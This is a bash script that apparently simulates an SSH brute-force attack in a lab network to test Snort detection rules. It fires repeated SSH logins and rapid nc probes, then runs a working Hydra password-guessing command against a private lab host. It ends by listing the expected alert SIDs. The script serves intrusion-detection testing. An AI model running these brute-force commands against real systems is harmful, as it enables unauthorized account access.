#!/bin/bash

# ============================================
# SSH Brute Force Attack Simulation
# Using Hydra
# ============================================

SSH_SERVER="172.20.0.30"
SSH_PORT="22"
USERNAME="testuser"
WORDLIST="/opt/wordlists/passwords.txt"

echo "╔══════════════════════════════════════════════════════════════╗"
echo "║           SSH BRUTE FORCE ATTACK SIMULATION                  ║"
echo "╚══════════════════════════════════════════════════════════════╝"
echo ""
echo "[*] Target: $SSH_SERVER:$SSH_PORT"
echo "[*] Username: $USERNAME"
echo "[*] Wordlist: $WORDLIST"
echo ""

# First, generate some SSH connection attempts
echo "[1/3] Generating SSH connection attempts..."
for i in {1..10}; do
    timeout 2 ssh -o StrictHostKeyChecking=no -o BatchMode=yes \
        -o ConnectTimeout=1 $USERNAME@$SSH_SERVER 2>/dev/null &
done
wait
echo "[+] SSH connection attempts generated"
echo ""
sleep 2

# Multiple rapid connection attempts (trigger brute force detection)
echo "[2/3] Rapid SSH connection attempts..."
for i in {1..20}; do
    nc -z -w1 $SSH_SERVER $SSH_PORT 2>/dev/null &
done
wait
echo "[+] Rapid connections complete"
echo ""
sleep 2

# Hydra brute force attack
echo "[3/3] Running Hydra SSH Brute Force..."
echo "Command: hydra -l $USERNAME -P $WORDLIST -t 4 -V ssh://$SSH_SERVER:$SSH_PORT"
echo ""

# Run hydra with limited attempts (to not actually compromise the system)
hydra -l $USERNAME -P $WORDLIST -t 4 -V -f ssh://$SSH_SERVER:$SSH_PORT 2>&1 | head -100

echo ""
echo "╔══════════════════════════════════════════════════════════════╗"
echo "║           SSH BRUTE FORCE COMPLETE                           ║"
echo "╚══════════════════════════════════════════════════════════════╝"
echo ""
echo "[*] Snort should have detected the following:"
echo "    - SSH Connection Attempts (SID: 1000020)"
echo "    - SSH Brute Force Attack (SID: 1000021)"
echo "    - Rapid SSH Connections (SID: 1000023)"
echo ""
